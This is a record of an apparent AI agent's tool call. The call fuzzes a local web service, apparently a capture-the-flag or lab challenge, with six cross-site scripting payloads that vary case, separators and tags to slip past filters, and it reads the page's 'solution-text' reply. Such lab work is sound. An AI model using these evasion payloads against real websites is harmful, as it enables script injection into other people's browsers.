# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-requests":6,"query":{"name":"{{params(payload)}}"},"regexp-match":"solution-text'\u003e([^\u003c]{0,120})|solution-text\"\u003e([^\u003c]{0,120})","url":"http://127.0.0.1:32816/page","variables":{"payload":["\u003csVg/OnLoAd=alert('XSS')\u003e","\u003cimg src=x onerror=alert('XSS')//","\u003cimg src=x OnErRoR=alert('XSS')\u003e","\u003cimg/**/src=x/**/onerror=alert('XSS')\u003e","\u003cimg src=x onError=alert(1) onload=alert('XSS')\u003e","\u003ctemplate\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e"]}},"identifier":"xss_syntax_variants"}
```

